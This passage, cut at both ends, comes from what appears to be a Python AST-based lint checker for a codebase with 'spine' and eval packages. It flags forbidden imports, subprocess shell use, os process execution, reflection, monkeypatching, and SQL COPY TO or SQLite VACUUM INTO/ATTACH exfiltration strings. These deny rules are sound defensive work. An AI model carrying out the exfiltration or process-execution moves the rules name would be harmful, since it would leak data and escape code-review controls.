                        f"{rel_posix}:L{node.lineno}: unallowlisted importlib import"
                    )
                if mod in GATED_PARENT_PACKAGES:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden parent-package import {mod!r}"
                    )
                if mod == "packages.spine.understand.client" or mod.startswith("packages.spine.understand.client."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module import of {mod!r}"
                    )
                if mod == "packages.spine.understand.provider" or mod.startswith("packages.spine.understand.provider."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module import of {mod!r}"
                    )
                if mod == "packages.spine.understand.router" or mod.startswith("packages.spine.understand.router."):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden whole-module import of {mod!r}"
                    )
                if mod == "packages.spine.notify.wire_transport" and rel_posix not in ALLOWED_WIRE_TRANSPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted wire_transport import"
                    )
                if mod == "packages.spine.api.oidc" and rel_posix not in ALLOWED_OIDC_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted oidc import"
                    )
                if mod == "packages.spine.proof.tsa" and rel_posix not in ALLOWED_TSA_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted proof.tsa import"
                    )
                if mod == "packages.spine.proof.export" and rel_posix not in ALLOWED_WRITE_EXPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted whole-module proof.export import"
                    )

        elif isinstance(node, ast.ImportFrom):
            mod = _resolve_import_module(rel_posix, node)
            top = mod.split(".")[0] if mod else ""
            names = [a.name for a in node.names]
            for a in node.names:
                if a.name == "*":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: wildcard star-import `from {mod} import *` forbidden"
                    )
                if a.name == "PROVIDERS" and a.asname is not None:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: aliased import of PROVIDERS (`as {a.asname}`) forbidden"
                    )
                # P0-1: Ban ALL transitive re-export imports of privileged/egress symbols outside exact owning modules!
                if a.name in FORBIDDEN_REEXPORT_SYMBOLS and (mod, a.name) not in ALLOWED_OWNING_REEXPORT_SOURCES:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden transitive re-export import `from {mod} import {a.name}`"
                    )
            if top and top not in allowed_top:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted from-import {mod!r}"
                )
            if forbid_test_imports:
                mod_parts = mod.split(".") if mod else []
                for nm in names:
                    if "tests" in mod_parts or nm == "tests":
                        if (rel_posix, mod, nm) not in ALLOWED_EVAL_TEST_IMPORTS:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden test import from {mod!r} import {nm!r}"
                            )
            if top == "socket" and rel_posix not in ALLOWED_SOCKET_IMPORTERS:
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted socket import")
            if top == "http":
                if not (
                    mod == "http"
                    and names == ["HTTPStatus"]
                    and all(a.asname is None for a in node.names)
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted http from-import `from {mod} import {names}`"
                    )
            if top == "logging":
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden logging from-import `from {mod} import {names}` (use bare `import logging`)"
                )
            if top == "inspect":
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden inspect from-import `from {mod} import {names}`"
                )
            if top == "starlette":
                allowed_st = ALLOWED_STARLETTE_IMPORTS.get(rel_posix, frozenset())
                for a in node.names:
                    if (mod, a.name) not in allowed_st or (
                        a.asname is not None and not (a.name == "HTTPException" and a.asname == "StarletteHTTPException")
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted starlette import `from {mod} import {a.name}`"
                        )
            if top == "fastapi":
                allowed_fa = ALLOWED_FASTAPI_GENERAL_IMPORTS | ALLOWED_FASTAPI_FILE_EXTRA_IMPORTS.get(rel_posix, frozenset())
                for a in node.names:
                    if (mod, a.name) not in allowed_fa or (
                        a.asname is not None and not (mod == "fastapi" and a.name == "Path" and a.asname == "PathParam")
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted fastapi import `from {mod} import {a.name}`"
                        )
            if top == "sqlite3":
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden sqlite3 from-import `from {mod} import {names}`"
                )
            if (mod == "urllib.request" or (mod == "urllib" and "request" in names)):
                if rel_posix not in ALLOWED_URLLIB_REQUEST_IMPORTERS:
                    findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted urllib.request import")
                elif rel_posix == "packages/spine/api/app.py" and any(n != "parse_http_list" for n in names):
                    findings.append(f"{rel_posix}:L{node.lineno}: api/app.py may only import parse_http_list from urllib.request")
            if top == "subprocess":
                if rel_posix not in ALLOWED_SUBPROCESS_IMPORTERS:
                    findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted subprocess import")
                else:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: from-import of subprocess forbidden (must use `import subprocess`)"
                    )
            if mod in ("os", "posix", "sys"):
                if not (rel_posix in ALLOWED_SYS_MODULES_FILES and mod == "sys" and names == ["modules"]):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden from-import `from {mod} import {names}`"
                    )
            if mod == "sys" and any(n in ("modules", "_getframe", "*") for n in names):
                if not (rel_posix in ALLOWED_SYS_MODULES_FILES and names == ["modules"]):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden `from sys import {names}`"
                    )
            if mod in ("os", "posix") and any(n in FORBIDDEN_OS_EXEC_ATTRS or n == "*" for n in names):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden os process-exec import {names}"
                )
            if mod == "inspect" and any(n in (FORBIDDEN_REFLECTION_NAMES | {"stack"}) or n == "*" for n in names):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden inspect reflection import {names}"
                )
            if mod in ("packages", "packages.spine") and any(
                n in ("understand", "notify", "api", "proof", "spine") for n in names
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden parent-package from-import `from {mod} import {names}`"
                )
            if top == "importlib" and rel_posix not in ALLOWED_IMPORTLIB_IMPORTERS:
                findings.append(f"{rel_posix}:L{node.lineno}: unallowlisted importlib import")

            # Gate understand.client & understand.provider (both `from ...client import x` and `from ...understand import client`)
            # Also ban aliasing (`as ...`) on ALL gated understand.{client,provider,router} imports (P0-1 / P0-4)!
            if mod == "packages.spine.understand.client":
                allowed_syms = ALLOWED_UNDERSTAND_CLIENT_IMPORTERS.get(rel_posix, frozenset())
                for a in node.names:
                    nm = a.name
                    if nm == "*" or nm not in allowed_syms or a.asname is not None:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted/aliased understand.client symbol {nm!r}"
                        )
            elif mod == "packages.spine.understand" and "client" in names:
                if rel_posix not in ALLOWED_EVAL_CLIENT_MODULE_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden module import `from packages.spine.understand import client`"
                    )
                else:
                    for a in node.names:
                        if a.name == "client":
                            if a.asname is not None and not (
                                rel_posix == "evals/tranche/adversarial_eval.py"
                                and a.asname == "understand_client"
                            ):
                                findings.append(
                                    f"{rel_posix}:L{node.lineno}: aliased import of understand.client forbidden"
                                )
                            module_alias_names.add(a.asname or a.name)

            if mod == "packages.spine.understand.provider" or (
                mod == "packages.spine.understand" and "provider" in names
            ):
                allowed_syms = ALLOWED_UNDERSTAND_PROVIDER_IMPORTERS.get(rel_posix, frozenset())
                if mod == "packages.spine.understand":
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden module import `from packages.spine.understand import provider`"
                    )
                else:
                    for a in node.names:
                        nm = a.name
                        if nm == "*" or nm not in allowed_syms or a.asname is not None:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: unallowlisted/aliased understand.provider symbol {nm!r}"
                            )

            # Gate understand.router (P0-1: closed importer allowlist for build_call & router!)
            if mod == "packages.spine.understand.router":
                allowed_rsyms = ALLOWED_UNDERSTAND_ROUTER_IMPORTERS.get(rel_posix, frozenset())
                for a in node.names:
                    nm = a.name
                    if nm == "*" or nm not in allowed_rsyms or a.asname is not None:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted/aliased understand.router symbol {nm!r}"
                        )
            elif mod == "packages.spine.understand" and "router" in names:
                if rel_posix not in ALLOWED_EVAL_ROUTER_MODULE_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden module import `from packages.spine.understand import router`"
                    )
                else:
                    for a in node.names:
                        if a.name == "router":
                            if a.asname is not None:
                                findings.append(
                                    f"{rel_posix}:L{node.lineno}: aliased import of understand.router forbidden"
                                )
                            module_alias_names.add(a.asname or a.name)

            # Track imported internal submodule names (from package parents like `packages.spine.api`)
            # in `module_alias_names` so attribute monkeypatching (`oidc.discover = ...`) and
            # non-Name module traversal (`(runs,)[0].client`) are caught!
            if (
                mod in ("packages", "packages.spine", "evals", "evals.tranche")
                or (mod.startswith("packages.spine.") and mod.count(".") == 2)
            ):
                for a in node.names:
                    if a.name != "*" and a.name[0:1].islower():
                        module_alias_names.add(a.asname or a.name)

            if (
                mod == "packages.spine.notify.wire_transport"
                or (mod == "packages.spine.notify" and "wire_transport" in names)
            ) and rel_posix not in ALLOWED_WIRE_TRANSPORT_IMPORTERS:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted wire_transport import"
                )
            if (
                mod == "packages.spine.api.oidc"
                or (mod == "packages.spine.api" and "oidc" in names)
            ) and rel_posix not in ALLOWED_OIDC_IMPORTERS:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted oidc import"
                )
            if (
                mod == "packages.spine.proof.tsa"
                or (mod == "packages.spine.proof" and "tsa" in names)
            ) and rel_posix not in ALLOWED_TSA_IMPORTERS:
                findings.append(
                    f"{rel_posix}:L{node.lineno}: unallowlisted proof.tsa import"
                )
            if mod == "packages.spine.proof.export":
                if ("write_export" in names or "*" in names) and rel_posix not in ALLOWED_WRITE_EXPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted write_export import"
                    )
            elif mod == "packages.spine.proof" and "export" in names:
                if rel_posix not in ALLOWED_WRITE_EXPORT_IMPORTERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: unallowlisted proof.export module import"
                    )

    # ── Pass B: Module-level & Per-function Unified Resolution + Reflection + Payload + Invariant D ──
    mod_str_env, mod_seq_env, mod_alias_env = _build_scope_envs(tree.body)
    # Propagate aliases of imported modules (e.g. `s = sys` -> `s` is a module alias!)
    for var_name, target in mod_alias_env.items():
        if target in module_alias_names or target.split(".")[0] in module_alias_names:
            module_alias_names.add(var_name)

    # Unified Pass-1: detect ALL referenced PERSON_DATA_TABLES across the entire module
    # using the EXACT SAME `_resolve_str_values` resolver as Pass 2!
    person_tables_referenced: set[str] = set()

    def _scan_scope(
        stmts: list[ast.stmt],
        func_node: ast.FunctionDef | ast.AsyncFunctionDef | None,
        parent_str_env: dict[str, set[str]],
        parent_seq_env: dict[str, list[set[str]]],
        parent_alias_env: dict[str, str],
        scope_mod_aliases: set[str],
    ) -> list[tuple[ast.Call, ast.AST | None, str, ast.FunctionDef | ast.AsyncFunctionDef | None]]:
        str_env, seq_env, alias_env = _build_scope_envs(
            stmts, parent_str_env, parent_seq_env, parent_alias_env
        )
        # Track single-assignment local expressions in this scope only (e.g., `flags = os.O_RDONLY | ...`)
        # AND evict ANY name with >1 total bindings (including for/with/MatchAs/AugAssign — closes B4.11!).
        scope_mod = ast.Module(body=stmts, type_ignores=[])
        scope_bind_counts = _all_binding_counts(scope_mod)
        expr_env: dict[str, ast.AST] = {}
        expr_counts: dict[str, int] = {}
        _expr_stack: list[ast.AST] = list(stmts)
        while _expr_stack:
            s_node = _expr_stack.pop()
            if isinstance(s_node, ast.Assign):
                for t in s_node.targets:
                    if isinstance(t, ast.Name):
                        expr_counts[t.id] = expr_counts.get(t.id, 0) + 1
                        expr_env[t.id] = s_node.value
            if not isinstance(s_node, (ast.FunctionDef, ast.AsyncFunctionDef)):
                _expr_stack.extend(ast.iter_child_nodes(s_node))
        for k, cnt in expr_counts.items():
            if cnt > 1 or scope_bind_counts.get(k, 0) != 1:
                expr_env.pop(k, None)

        local_mod_aliases = set(scope_mod_aliases)
        for var_name, target in alias_env.items():
            if target in local_mod_aliases or target.split(".")[0] in local_mod_aliases:
                local_mod_aliases.add(var_name)

        writes_found: list[tuple[ast.Call, ast.AST | None, str, ast.FunctionDef | ast.AsyncFunctionDef | None]] = []

        # Collect nodes belonging directly to this scope (not descending into nested defs,
        # which get their own recursive `_scan_scope` with full local env!).
        def _walk_own(node: ast.AST) -> None:
            if id(node) in doc_ids:
                return

            # Recurse into nested functions with inherited envs
            if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)) and node is not func_node:
                writes_found.extend(
                    _scan_scope(
                        node.body, node, str_env, seq_env, alias_env, local_mod_aliases
                    )
                )
                return

            # 0. Any `ast.Name` Load of forbidden builtins/reflection names OR non-call `vars`/`getattr`/`open`
            if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load):
                if node.id in FORBIDDEN_BUILTINS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden reflection/exec builtin reference {node.id!r}"
                    )
                elif node.id in FORBIDDEN_REFLECTION_NAMES:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden reflection symbol {node.id!r}"
                    )
                elif node.id == "vars":
                    site = (rel_posix, func_node.name if func_node else "<module>")
                    if site not in ALLOWED_VARS_SITES or id(node) not in direct_call_func_ids:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden vars reference outside direct audited call"
                        )
                elif node.id == "getattr" and id(node) not in direct_call_func_ids:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden non-call reference/aliasing of getattr"
                    )
                elif tree_kind == "packages" and node.id == "open" and id(node) not in direct_call_func_ids:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden non-call reference/aliasing of open"
                    )
                elif node.id in ("build_call", "stream_call", "make_anthropic_call", "make_openai_compat_call") and id(node) not in direct_call_func_ids:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden non-call reference/aliasing of {node.id}"
                    )

            # 0b. Exhaustive read-only invariant on PROVIDERS / *.PROVIDERS (blocks dict.update(PROVIDERS, ...),
            #     aliasing, subscript store, .update/.setdefault, passing PROVIDERS to helpers in ONE rule!)
            if (
                isinstance(node, ast.Name)
                and isinstance(node.ctx, ast.Load)
                and node.id == "PROVIDERS"
                and id(node) not in allowed_providers_load_ids
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden non-read-only reference to PROVIDERS"
                )
            if (
                isinstance(node, ast.Attribute)
                and isinstance(node.ctx, ast.Load)
                and node.attr == "PROVIDERS"
                and id(node) not in allowed_providers_load_ids
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden non-read-only reference to .PROVIDERS"
                )
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Subscript) and _is_providers_ref(tgt.value):
                        findings.append(f"{rel_posix}:L{node.lineno}: forbidden mutation of PROVIDERS[...]")
                    elif isinstance(tgt, ast.Name) and tgt.id == "PROVIDERS" and rel_posix != "packages/spine/understand/router.py":
                        findings.append(f"{rel_posix}:L{node.lineno}: forbidden rebinding of PROVIDERS")
            elif isinstance(node, ast.AugAssign):
                if _is_providers_ref(node.target):
                    findings.append(f"{rel_posix}:L{node.lineno}: forbidden augmented mutation of PROVIDERS")

            # 0c. Exhaustive `subprocess` / `os` / `posix` / `sys` / `logging` / `inspect` / `sqlite3` module Load check
            #     (forbids aliasing `sp = subprocess`, `[logging][0].FileHandler(...)`, `[sqlite3][0].connect(...)`,
            #     `[os][0].system(...)`, `(lambda m: m.run(...))(subprocess)`, etc. in ONE closed-positive rule!)
            if (
                isinstance(node, ast.Name)
                and isinstance(node.ctx, ast.Load)
                and node.id in ("subprocess", "os", "posix", "sys", "logging", "inspect", "sqlite3")
                and id(node) not in allowed_sys_os_sub_load_ids
            ):
                findings.append(
                    f"{rel_posix}:L{node.lineno}: forbidden non-attribute reference/aliasing of {node.id} module"
                )

            # 1. Check Pydantic BaseModel / class field definitions for training flags
            if isinstance(node, ast.ClassDef):
                for cls_stmt in node.body:
                    if isinstance(cls_stmt, ast.AnnAssign) and isinstance(cls_stmt.target, ast.Name):
                        _check_training_key_value(
                            rel_posix, cls_stmt.lineno, {cls_stmt.target.id}, cls_stmt.value, findings
                        )
                    elif isinstance(cls_stmt, ast.Assign):
                        for tgt in cls_stmt.targets:
                            if isinstance(tgt, ast.Name):
                                _check_training_key_value(
                                    rel_posix, cls_stmt.lineno, {tgt.id}, cls_stmt.value, findings
                                )

            # 2. Check string / TemplateStr / JoinedStr / sliced / decoded values for:
            #    - PERSON_DATA_TABLES (unified Pass 1!)
            #    - SQL COPY ... TO
            #    - Forbidden training paths & headers
            if (
                (isinstance(node, ast.Constant) and isinstance(node.value, (str, bytes, bytearray)))
                or isinstance(node, ast.JoinedStr)
                or (_AST_TEMPLATE_STR is not None and isinstance(node, _AST_TEMPLATE_STR))
                or isinstance(node, ast.Subscript)
                or (isinstance(node, ast.BinOp) and isinstance(node.op, (ast.Add, ast.Mod)))
                or (isinstance(node, ast.Call) and _is_str_resolvable_call(node))
                or (isinstance(node, ast.AugAssign) and isinstance(node.op, ast.Add) and isinstance(node.target, ast.Name))
            ):
                if isinstance(node, ast.AugAssign) and isinstance(node.target, ast.Name):
                    vals = set(str_env.get(node.target.id, set()))
                else:
                    vals, _ = _resolve_str_values(node, str_env, seq_env=seq_env)
                for s in vals:
                    for tm in _PERSON_TABLE_RE.finditer(s):
                        person_tables_referenced.add(tm.group(0).lower())
                    s_nocomment = _SQL_COMMENT_RE.sub(" ", s)
                    if tree_kind == "packages" and _SQL_COPY_TO_RE.search(s_nocomment):
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden SQL COPY ... TO statement"
                        )
                    if tree_kind == "packages" and _SQL_SQLITE_EXFIL_RE.search(s_nocomment):
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden SQLite VACUUM INTO / ATTACH statement"
                        )
                    if _FORBIDDEN_TRAINING_PATH_RE.search(s) and "/" in s and " " not in s.strip():
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden training/upload endpoint path {s!r}"
                        )
                    if s.strip().lower() in FORBIDDEN_TRAINING_HEADERS:
                        findings.append(
                            f"{rel_posix}:L{getattr(node, 'lineno', 0)}: forbidden training/sharing header {s!r}"
                        )

            # 3. Check dict literals, DictComp, dict(...), dict(zip(...)), dict.fromkeys(...)
            if isinstance(node, ast.Dict):
                for k_node, v_node in zip(node.keys, node.values):
                    if k_node is None:
                        continue
                    kvals, _ = _resolve_str_values(k_node, str_env, seq_env=seq_env)
                    _check_training_key_value(rel_posix, node.lineno, kvals, v_node, findings)
            elif isinstance(node, ast.DictComp):
                kvals, _ = _resolve_str_values(node.key, str_env, seq_env=seq_env)
                # Also resolve comprehension generator iterable if it's a literal/var sequence!
                for gen in node.generators:
                    seq = _resolve_seq_of_strings(gen.iter, str_env, seq_env)
                    if seq:
                        for item_set in seq:
                            kvals |= item_set
                _check_training_key_value(rel_posix, node.lineno, kvals, node.value, findings)

            # 4. Subscript assignment `body[key] = val`
            if isinstance(node, ast.Assign):
                for tgt in node.targets:
                    if isinstance(tgt, ast.Subscript):
                        kvals, _ = _resolve_str_values(tgt.slice, str_env, seq_env=seq_env)
                        _check_training_key_value(rel_posix, node.lineno, kvals, node.value, findings)

            # 4b. Forbidden reflection dunder attribute access, module monkeypatching, os exec, gated submodule traversal & sys.modules
            if isinstance(node, ast.Attribute):
                # P0-3 / P0-4 / P0-A: Ban Store (monkeypatching) on ANY imported module attribute,
                # including container-wrapped modules like `(json,)[0].dumps = ...` or `(os.path,)[0].join = ...`!
                if isinstance(node.ctx, ast.Store):
                    if any(
                        isinstance(sn, ast.Name) and sn.id in local_mod_aliases
                        for sn in ast.walk(node.value)
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden module attribute monkeypatch `{ast.unparse(node)} = ...`"
                        )
                if node.attr in FORBIDDEN_REFLECTION_DUNDERS:
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden reflection attribute .{node.attr}"
                    )
                if node.attr == "__class__":
                    if (rel_posix, ast.unparse(node)) not in ALLOWED_CLASS_DUNDER_SITES:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden .__class__ reflection access"
                        )
                if node.attr in FORBIDDEN_BUILTINS:
                    if not (
                        node.attr == "compile"
                        and isinstance(node.value, ast.Name)
                        and node.value.id == "re"
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden reflection/exec builtin attribute .{node.attr}"
                        )
                # P0-1: Unconditionally ban FORBIDDEN_REEXPORT_SYMBOLS on ANY ast.Attribute receiver
                # (catches `session.oidc`, `verify.subprocess`, `packages.spine.api.session.oidc`,
                # `(session,)[0].oidc`, `worker.build_call`, `types._io.FileIO`, etc.), carving out ONLY exact audited owners!
                if node.attr in FORBIDDEN_REEXPORT_SYMBOLS:
                    is_allowed_owner_attr = (
                        (
                            node.attr == "socket"
                            and isinstance(node.value, ast.Name)
                            and node.value.id == "socket"
                            and rel_posix in ALLOWED_SOCKET_IMPORTERS
                        )
                        or (
                            node.attr == "socket"
                            and rel_posix == "packages/spine/operations/beat_watch.py"
                            and ast.unparse(node) == "self.pgconn.socket"
                        )
                        or (
                            node.attr == "build_call"
                            and rel_posix == "evals/tranche/adversarial_eval.py"
                            and isinstance(node.value, ast.Name)
                            and node.value.id == "router"
                        )
                    )
                    if not is_allowed_owner_attr:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden transitive/privileged attribute .{node.attr}"
                        )
                if node.attr == "exec_module":
                    if (rel_posix, ast.unparse(node)) not in ALLOWED_EXEC_MODULE_SITES:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden .exec_module outside audited corpus_harness loader"
                        )
                if node.attr == "__dict__":
                    if (rel_posix, ast.unparse(node)) not in ALLOWED_DICT_DUNDER_SITES:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden .__dict__ access"
                        )
                if node.attr == "__setattr__":
                    if not (
                        rel_posix in ALLOWED_OBJECT_SETATTR_FILES
                        and isinstance(node.value, ast.Name)
                        and node.value.id == "object"
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden .__setattr__ access"
                        )
                if (
                    node.attr in FORBIDDEN_OS_EXEC_ATTRS
                    and isinstance(node.value, ast.Name)
                    and (node.value.id in ("os", "posix") or alias_env.get(node.value.id) in ("os", "posix"))
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden process execution os.{node.attr}"
                    )
                if (
                    node.attr == "modules"
                    and isinstance(node.value, ast.Name)
                    and (node.value.id == "sys" or alias_env.get(node.value.id) == "sys")
                    and rel_posix not in ALLOWED_SYS_MODULES_FILES
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden sys.modules access"
                    )
                # Narrow `logging.<attr>` & `inspect.<attr>` allowlists (P0-2):
                if isinstance(node.value, ast.Name):
                    vbase = alias_env.get(node.value.id, node.value.id)
                    if vbase == "logging" and node.attr not in ALLOWED_LOGGING_ATTRS:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden logging attribute logging.{node.attr}"
                        )
                    if vbase == "inspect" and (
                        rel_posix not in ALLOWED_INSPECT_IMPORTERS
                        or node.attr not in ALLOWED_INSPECT_ATTRS
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden inspect attribute inspect.{node.attr}"
                        )
                # Narrow-allowlist `evals/tranche/adversarial_eval.py`: ONLY `http.client.HTTPException`
                if (
                    rel_posix == "evals/tranche/adversarial_eval.py"
                    and isinstance(node.value, ast.Attribute)
                    and isinstance(node.value.value, ast.Name)
                    and node.value.value.id == "http"
                    and node.value.attr == "client"
                    and node.attr != "HTTPException"
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: adversarial_eval.py may only reference http.client.HTTPException, got .{node.attr}"
                    )
                # Exhaustive `subprocess.<attr>` check: forbid non-call refs to exec funcs & ANY non-SubprocessError in worker.py!
                if isinstance(node.value, ast.Name) and node.value.id == "subprocess":
                    if rel_posix == "packages/spine/worker.py":
                        if node.attr != "SubprocessError":
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: worker.py may only reference subprocess.SubprocessError, got .{node.attr}"
                            )
                    elif node.attr not in ALLOWED_SUBPROCESS_NON_EXEC_ATTRS and id(node) not in direct_call_func_ids:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden non-call reference/aliasing of subprocess.{node.attr}"
                        )
                if node.attr in GATED_SUBMODULE_ATTRS:
                    mod_ref_in_receiver = (
                        (isinstance(node.value, ast.Name) and node.value.id in local_mod_aliases)
                        or (
                            not isinstance(node.value, ast.Name)
                            and any(
                                isinstance(sn, ast.Name) and sn.id in local_mod_aliases
                                for sn in ast.walk(node.value)
                            )
                        )
                    )
                    if mod_ref_in_receiver:
                        is_allowed_http_client = (
                            node.attr == "client"
                            and isinstance(node.value, ast.Name)
                            and node.value.id == "http"
                            and alias_env.get("http") == "http.client"
                            and rel_posix in ALLOWED_HTTP_CLIENT_IMPORTERS
                        )
                        is_allowed_urllib_request = (
                            node.attr == "request"
                            and isinstance(node.value, ast.Name)
                            and node.value.id == "urllib"
                            and rel_posix in ALLOWED_URLLIB_REQUEST_IMPORTERS
                            and rel_posix != "packages/spine/api/app.py"
                        )
                        is_allowed_oidc_provider = (
                            node.attr == "provider"
                            and isinstance(node.value, ast.Name)
                            and node.value.id == "oidc"
                            and rel_posix == "packages/spine/api/session.py"
                        )
                        if not is_allowed_http_client and not is_allowed_urllib_request and not is_allowed_oidc_provider:
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden module attribute traversal .{node.attr}"
                            )
                # Finding 4b & 4d: ban ALL non-call persistence attribute loads in packages/
                # (except exact `psycopg.Connection` and `transport.Connection` type annotations!)
                if (
                    tree_kind == "packages"
                    and isinstance(node.ctx, ast.Load)
                    and node.attr in PERSISTENCE_NON_CALL_ATTRS
                    and id(node) not in direct_call_func_ids
                ):
                    is_allowed_conn_type = (
                        node.attr == "Connection"
                        and isinstance(node.value, ast.Name)
                        and node.value.id in ("psycopg", "transport")
                    )
                    if not is_allowed_conn_type:
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: forbidden non-call persistence reference .{node.attr}"
                        )

            # 5. Calls: reflection, dict builders, subprocess audit, forbidden attributes, file writes
            if isinstance(node, ast.Call):
                fn = node.func
                # Forbid PROVIDERS.update / setdefault / __setitem__
                if (
                    isinstance(fn, ast.Attribute)
                    and isinstance(fn.value, ast.Name)
                    and fn.value.id == "PROVIDERS"
                    and fn.attr in ("update", "setdefault", "__setitem__", "pop", "popitem", "clear")
                ):
                    findings.append(
                        f"{rel_posix}:L{node.lineno}: forbidden mutating call PROVIDERS.{fn.attr}()"
                    )

                # Audit `logging.basicConfig(...)` (P0-2 B2.3): forbid filename=, handlers=, stream=, positional or **kwargs!
                if (
                    isinstance(fn, ast.Attribute)
                    and isinstance(fn.value, ast.Name)
                    and alias_env.get(fn.value.id, fn.value.id) == "logging"
                    and fn.attr == "basicConfig"
                ):
                    if node.args or _has_star_args_or_kwargs(node):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: logging.basicConfig() forbids positional/*args/**kwargs"
                        )
                    for kw in node.keywords:
                        if kw.arg is not None and kw.arg not in ("level", "format"):
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden logging.basicConfig({kw.arg}=...)"
                            )

                # Gate `build_call(...)` to exact audited callers (P0-1):
                if (
                    (isinstance(fn, ast.Name) and alias_env.get(fn.id, fn.id) in ("build_call", "packages.spine.understand.router.build_call"))
                    or (isinstance(fn, ast.Attribute) and fn.attr == "build_call")
                ):
                    fn_nm = func_node.name if func_node else "<module>"
                    if (rel_posix, fn_nm) not in (
                        ("packages/spine/worker.py", "assemble_understanding"),
                        ("evals/tranche/probe_dag.py", "main"),
                        ("evals/tranche/adversarial_eval.py", "_ensure_callable"),
                    ):
                        findings.append(
                            f"{rel_posix}:L{node.lineno}: unallowlisted build_call() invocation in {fn_nm}()"
                        )

                # Audit ALL subprocess.* exec calls across ALL 7 allowlisted importers (plus aliases!)
                if isinstance(fn, ast.Attribute) and isinstance(fn.value, ast.Name):
                    sub_base = alias_env.get(fn.value.id, fn.value.id)
                    if sub_base == "subprocess" and fn.attr in (
                        "run", "Popen", "call", "check_call", "check_output",
                        "getoutput", "getstatusoutput",
                    ):
                        # Unconditionally forbid *args/**kwargs, shell=True/dynamic, executable=, preexec_fn= (P0-3/P0-4 B4.10)!
                        if _has_star_args_or_kwargs(node):
                            findings.append(
                                f"{rel_posix}:L{node.lineno}: forbidden *args/**kwargs in subprocess.{fn.attr}()"
                            )
                        for kw in node.keywords:
                            if kw.arg == "shell" and not (isinstance(kw.value, ast.Constant) and kw.value.value is False):
                                findings.append(
                                    f"{rel_posix}:L{node.lineno}: forbidden shell=True/dynamic in subprocess.{fn.attr}()"
                                )
                            elif kw.arg in ("executable", "preexec_fn"):
                                findings.append(
                                    f"{rel_posix}:L{node.lineno}: forbidden {kw.arg}= override in subprocess.{fn.attr}()"
                                )
                        cmd_arg = node.args[0] if node.args else next(
